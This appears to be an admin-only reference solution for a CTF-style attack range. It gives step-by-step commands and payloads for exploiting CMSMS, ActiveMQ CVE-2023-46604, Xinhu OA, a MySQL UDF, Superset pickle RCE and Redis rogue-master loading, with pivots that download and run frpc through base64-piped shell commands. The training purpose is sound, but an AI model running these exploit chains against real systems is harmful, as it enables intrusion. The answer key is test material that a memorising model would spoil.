# range-4 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`range-4` · 来源文件：`writeup.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: writeup.md -->

# Range-4 Writeup

## Source Notes

This writeup is based on the local Range-4 files:

- `wp.md` and `solution.md` for the original walkthrough.
- `poc.sh` for the partially validated automation path.
- `cmsms/poc.py`, `cmsms/sql.py`, `activemq/poc.py`, `activemq/pwn.xml`, `xinhu/poc.txt`, `mysqludf/*`, and `superset/*` for component-level exploit details.
- `docker-compose.cage.yml`, `docker-compose.yml`, `challenge.json`, and the service Dockerfiles for topology, credentials, flag paths, and verifier behavior.

Important caveats from the local files:

- `poc.sh` states that CMSMS, ActiveMQ, the first two SOCKS pivots, and Xinhu login were validated, but flag4 and later were not completed in that script.
- The old notes use fixed example networks from previous runs. The current range allocates subnet prefixes dynamically through `challenge.json`; use the environment variables shown below instead of hard-coding old IPs.
- `superset/exploit.sh` is a useful request-order reference, but it uses `docker exec`. In the actual range rules, translate those requests to proxied HTTP through the pivot chain.
- The Redis writeup in `wp.md` references a `redis/redis-rogue-getshell` directory, but this checkout only contains the Redis target Dockerfile under `range-4/redis`.

## Rules

Do not read flags from local source files, Docker layers, or `docker exec`. The intended route is to exploit each service in sequence and pivot through the compromised hosts.

The current verifier checks marker files rather than flag strings. After obtaining command execution on each in-chain service, create the user marker:

```text
/tmp/range4_user_shell_marker
```

After obtaining a real root-level execution path on that service, create the root marker:

```text
/root/range4_root_shell_marker
```

The checked services are `cmsms-web`, `activemq`, `xinhu-oa`, `mysql-udf`, `superset`, and `redis`. The local PoC notes explicitly document a root escalation path for CMSMS. For other services, only create the root marker if the execution context actually has the required OS privileges.

## Topology

The intended path is:

```text
cmsms-web
  -> activemq
    -> xinhu-oa
      -> mysql-udf
    -> superset
      -> redis
```

Use these address placeholders:

| Role | Address |
|---|---|
| CMSMS DMZ address | `${DMZ_NET_PREFIX}.4` |
| CMSMS pivot address | `${DMZ_TO_MQ_NET_PREFIX}.3` |
| ActiveMQ pivot address | `${DMZ_TO_MQ_NET_PREFIX}.2` |
| Xinhu OA address | `${MQ_TO_XINHU_NET_PREFIX}.3` |
| MySQL UDF address | `${XINHU_TO_DB_NET_PREFIX}.2` |
| Superset address | `${MQ_TO_SUPERSET_NET_PREFIX}.3` |
| Redis address | `${SUPERSET_TO_REDIS_NET_PREFIX}.2` |

If you run the legacy local compose with host port publishing enabled, CMSMS is normally exposed on `127.0.0.1:${CMSMS_HTTP_PORT:-10090}`. In cage-style runs, the attacker is placed on `dmz_net`, so use `http://${DMZ_NET_PREFIX}.4/`.

## Stage 1: CMSMS Initial Access

Target:

- Service: `cmsms-web`
- Component: CMS Made Simple 2.2.9.1
- Credentials: `admin / admin`
- Vulnerabilities: CVE-2019-9053 SQL injection, CVE-2021-26120 Smarty SSTI RCE, and SUID `find` privilege escalation

The local `cmsms/poc.py` combines the SQL injection/password reset logic with authenticated Smarty template RCE. With known credentials, use:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "id" -U admin -P admin
```

For cage-style access from `dmz_net`, point the same script at `${DMZ_NET_PREFIX}.4:80`.

Create the user marker:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "touch /tmp/range4_user_shell_marker" -U admin -P admin
```

The legacy flag file for this stage is:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "cat /home/www-data/flag1.txt" -U admin -P admin
```

Expected legacy value from the local image:

```text
[DYNAMIC_FLAG]
```

## Stage 2: CMSMS Root via SUID find

The CMSMS Dockerfile sets the SUID bit on `/usr/bin/find`. Use the existing web RCE to execute `find` against root-only paths:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "find /root/flag2.txt -exec cat {} +" -U admin -P admin
```

Create the root marker through the same SUID path:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "find /root -maxdepth 0 -exec touch /root/range4_root_shell_marker \\;" -U admin -P admin
```

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

Before moving deeper, read the operational note planted on the CMSMS host:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "find /root/.ops/oa-quicknote.txt -exec cat {} +" -U admin -P admin
```

It provides the Xinhu OA credential:

```text
admin / Admin@123
```

## Pivot 1: Host to CMSMS SOCKS

The local notes use `frp` to expose a SOCKS proxy through CMSMS. The first pivot is:

```text
attacker -> host frps:7000 <- CMSMS frpc -> SOCKS 127.0.0.1:6000
```

Use the current DMZ gateway as the frpc server address:

```toml
serverAddr = "${DMZ_NET_PREFIX}.1"
serverPort = 7000

[[proxies]]
name = "socks-cmsms"
type = "tcp"
remotePort = 6000

[proxies.plugin]
type = "socks5"
```

Commands containing `://`, pipes, braces, or shell metacharacters can break inside the Smarty template payload. Encode multi-command deployment scripts with base64 and decode them on the target:

```bash
DEPLOY_B64=$(cat <<'SCRIPT' | base64 -w0
cd /tmp
curl -s -o frpc http://${DMZ_NET_PREFIX}.1:8888/frpc
curl -s -o frpc.toml http://${DMZ_NET_PREFIX}.1:8888/frpc_cmsms.toml
chmod +x frpc
nohup /tmp/frpc -c /tmp/frpc.toml >/tmp/frpc.log 2>&1 &
SCRIPT
)

python3 cmsms/poc.py 127.0.0.1:10090 / "echo $DEPLOY_B64 | base64 -d | sh" -U admin -P admin
```

Validate ActiveMQ reachability through the first SOCKS proxy:

```bash
curl -x socks5h://127.0.0.1:6000 -s -o /dev/null -w "%{http_code}\n" \
  http://${DMZ_TO_MQ_NET_PREFIX}.2:8161/
```

A `401` response is expected from the ActiveMQ console.

## Stage 3: ActiveMQ RCE

Target:

- Service: `activemq`
- Component: Apache ActiveMQ 5.17.3 OpenWire
- Vulnerability: CVE-2023-46604
- Useful console credentials: `admin / admin`

The local `activemq/poc.py` sends an OpenWire payload that loads a remote Spring XML file through `ClassPathXmlApplicationContext`. Host the XML on CMSMS, because ActiveMQ can reach `${DMZ_TO_MQ_NET_PREFIX}.3`.

Example XML action:

```xml
<?xml version="1.0" encoding="UTF-8" ?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
       http://www.springframework.org/schema/beans/spring-beans.xsd">
  <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
    <constructor-arg>
      <list>
        <value>sh</value>
        <value>-c</value>
        <value>touch /tmp/range4_user_shell_marker; cat /opt/flags/flag3.txt > /opt/activemq/webapps/flag3.txt</value>
      </list>
    </constructor-arg>
  </bean>
</beans>
```

Write it into the CMSMS webroot through the CMSMS RCE:

```bash
python3 cmsms/poc.py 127.0.0.1:10090 / "echo <XML_BASE64> | base64 -d > /var/www/html/pwn.xml" -U admin -P admin
```

Then trigger CVE-2023-46604 against `${DMZ_TO_MQ_NET_PREFIX}.2:61616`. The stock `activemq/poc.py` opens a raw socket directly; run it through a SOCKS-aware wrapper or adapt the PySocks snippet from `poc.sh` so the OpenWire connection goes through `127.0.0.1:6000`.

The XML URL should be:

```text
http://${DMZ_TO_MQ_NET_PREFIX}.3/pwn.xml
```

Read the legacy flag through the first SOCKS proxy:

```bash
curl -x socks5h://127.0.0.1:6000 -s -u admin:admin \
  http://${DMZ_TO_MQ_NET_PREFIX}.2:8161/flag3.txt
```

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

## Pivot 2: CMSMS to ActiveMQ SOCKS

To reach Xinhu OA and Superset, create a second SOCKS pivot:

```text
attacker -> SOCKS 127.0.0.1:6000 -> CMSMS frps:7001 <- ActiveMQ frpc -> SOCKS ${DMZ_TO_MQ_NET_PREFIX}.3:6001
```

On CMSMS, start an frps listener on port `7001` and host `frpc` plus its ActiveMQ config from the CMSMS webroot.

ActiveMQ frpc config:

```toml
serverAddr = "${DMZ_TO_MQ_NET_PREFIX}.3"
serverPort = 7001

[[proxies]]
name = "socks-activemq"
type = "tcp"
remotePort = 6001

[proxies.plugin]
type = "socks5"
```

Use another ActiveMQ Spring XML command to download and start that frpc from CMSMS. After this, requests to Xinhu OA or Superset require nested SOCKS handling:

```text
outer SOCKS: 127.0.0.1:6000
inner SOCKS endpoint reached through outer SOCKS: ${DMZ_TO_MQ_NET_PREFIX}.3:6001
final target: ${MQ_TO_XINHU_NET_PREFIX}.3 or ${MQ_TO_SUPERSET_NET_PREFIX}.3
```

`poc.sh` contains a small `nested_http.py` helper that performs the outer SOCKS connection and then manually speaks the inner SOCKS handshake.

## Stage 4: Xinhu OA RCE

Target:

- Service: `xinhu-oa`
- Component: Xinhu OA v2.6.3
- Credential: `admin / Admin@123`
- Vulnerability: authenticated workflow PHP code-generation RCE

Login endpoint:

```text
POST /?a=check&m=login&ajaxbool=true
```

The username and password are base64-encoded in the form body:

```text
adminuser=YWRtaW4=&adminpass=QWRtaW5AMTIz=&jmpass=false&device=pc&ltypes=0
```

The core bug, as described in `xinhu/poc.txt`, is that workflow data from `flow_set` is used to generate PHP controller files:

```text
webmain/flow/input/mode_<modenum>Action.php
```

The UI save path filters characters through `xssrepstr`, so the writeup path uses the backup/restore SQL execution behavior described in `xinhu/poc.txt` to update `flow_set` with an injected `name` field. A minimal payload closes the generated comment block, runs PHP code, and reopens the comment:

```sql
UPDATE xinhu_flow_set
SET name='*/system($_GET["pwa"]);/*'
WHERE num='test123';
```

Trigger file generation by loading the workflow input page for that module. Then execute commands with either direct file access:

```text
/webmain/flow/input/mode_test123Action.php?pwa=id
```

or the routed action form described in the local note:

```text
/?d=flow&m=mode_test123|input&pwa=id
```

Use the RCE to create the user marker:

```text
pwa=touch /tmp/range4_user_shell_marker
```

Read the legacy flag:

```text
pwa=cat /opt/flags/flag4.txt
```

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

## Stage 5: MySQL UDF Command Execution

Target:

- Service: `mysql-udf`
- Component: MySQL 5.7
- Address: `${XINHU_TO_DB_NET_PREFIX}.2:3306`
- Credentials from compose and Xinhu config: `root / root`, `oa / oa123456`
- Intended weakness: writable plugin directory and unrestricted `secure_file_priv`

The local `mysqludf` directory provides:

- `exp.c`, exporting `sys_exec` and `sys_eval`.
- `exp.so`, a built UDF shared object.
- `so_to_sql_hex.py`, which converts a `.so` into a `SELECT ... INTO DUMPFILE` statement.

Generate the SQL:

```bash
cd mysqludf
./so_to_sql_hex.py exp.so
```

Use a MySQL client through the Xinhu branch pivot, or run it from a shell on `xinhu-oa`:

```bash
mysql -h ${XINHU_TO_DB_NET_PREFIX}.2 -u root -proot
```

Write and register the UDF:

```sql
SELECT 0x<hex_of_so> INTO DUMPFILE '/usr/lib64/mysql/plugin/exp.so';
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'exp.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'exp.so';
```

Create the user marker:

```sql
SELECT sys_exec('touch /tmp/range4_user_shell_marker');
```

The UDF runs in the MySQL server's OS context. Do not assume it can write `/root` unless your live instance proves that privilege level.

Read the legacy flag:

```sql
SELECT sys_eval('cat /opt/flags/flag5.txt');
```

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

Note: `mysqludf/edr-watch.sh` watches plugin and temporary directories and may delete obvious malicious shared objects based on strings such as `sys_exec` and `sys_eval`. Register the function immediately after writing the file, or adjust the module naming/content if the watcher wins the race in a live run.

## Stage 6: Superset Session Forgery and Pickle RCE

Target:

- Service: `superset`
- Component: Apache Superset 2.0.1
- Address: `${MQ_TO_SUPERSET_NET_PREFIX}.3:8088`
- Vulnerabilities: CVE-2023-27524 plus CVE-2023-37941

Superset uses the default Flask secret key:

```text
CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET
```

Forge an admin session:

```bash
flask-unsign --sign \
  --cookie '{"_user_id":1,"user_id":1}' \
  --secret 'CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET'
```

The local `superset_auth_bypass.py` can also validate the secret and produce a cookie.

The request order in `superset/exploit.sh` is:

1. Use the forged cookie to request `/api/v1/security/csrf_token/`.
2. Save the returned CSRF token and the new `Set-Cookie: session=...` value.
3. Create a dashboard with `POST /api/v1/dashboard/`.
4. Create a permalink with `POST /api/v1/dashboard/<id>/permalink`.
5. Create a SQLite database pointing to Superset metadata:

```json
{
  "database_name": "pwn",
  "sqlalchemy_uri": "sqlite+pysqlite:////app/superset_home/superset.db",
  "expose_in_sqllab": true,
  "allow_dml": true
}
```

6. Generate a pickle payload with `superset/superset_pickle_rce.py`.
7. Write the pickle into the `key_value` table through the old SQL Lab endpoint:

```text
POST /superset/sql_json/
```

8. Visit the permalink with an authenticated session:

```text
GET /superset/dashboard/p/<permalink_key>/
```

Generate an SQL payload:

```bash
python3 superset/superset_pickle_rce.py \
  -c 'touch /tmp/range4_user_shell_marker; cat /opt/flags/flag6.txt > /app/superset_home/flag6.txt' \
  -d sqlite
```

Then execute the printed `update key_value set value=X'...' where resource='dashboard_permalink';` statement through `/superset/sql_json/` using the proxied Superset session.

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

The Superset image also plants Redis connection details in `/app/pythonpath/redis-creds.conf`:

```text
redis.host=redis
redis.port=6379
redis.password=Redis@123
```

## Stage 7: Redis Rogue-Master Module Load RCE

Target:

- Service: `redis`
- Component: Redis 4.0.14
- Address: `${SUPERSET_TO_REDIS_NET_PREFIX}.2:6379`
- Password: `Redis@123`
- Intended weakness: protected mode disabled, module loading reachable through rogue-master replication

The Redis target is only reachable from the Superset-to-Redis network. Run the rogue master and Redis exploit tooling from a host Redis can connect back to, such as a Superset RCE-launched process, or establish another pivot from Superset into `superset_to_redis_net`.

The intended sequence from `solution.md` is:

```text
AUTH Redis@123
SLAVEOF <rogue_server> <rogue_port>
CONFIG SET dbfilename exp.so
<rogue master sends malicious module bytes as the replication payload>
MODULE LOAD ./exp.so
SLAVEOF NO ONE
system.exec "cat /opt/flags/flag7.txt"
```

Use the same command-execution primitive to create the user marker:

```text
system.exec "touch /tmp/range4_user_shell_marker"
```

Expected legacy value:

```text
[DYNAMIC_FLAG]
```

## Quick Checklist

1. Exploit CMSMS with `cmsms/poc.py`.
2. Use SUID `find` on CMSMS for root-level access and collect the Xinhu credential note.
3. Deploy the first SOCKS pivot through CMSMS.
4. Host a Spring XML payload on CMSMS and trigger ActiveMQ CVE-2023-46604 through the first SOCKS pivot.
5. Deploy the second SOCKS pivot from ActiveMQ back to CMSMS.
6. Log in to Xinhu OA with `admin / Admin@123`, abuse workflow controller generation, and pivot to MySQL.
7. Use the MySQL UDF payload from `mysqludf` for command execution on `mysql-udf`.
8. Forge a Superset session, write a malicious pickle through SQL Lab, and trigger it through a dashboard permalink.
9. Use Superset-to-Redis reachability to perform the Redis rogue-master module-load attack.
10. For the current verifier, create the user marker on each checked service and create root markers only after obtaining a genuine root-level execution path.
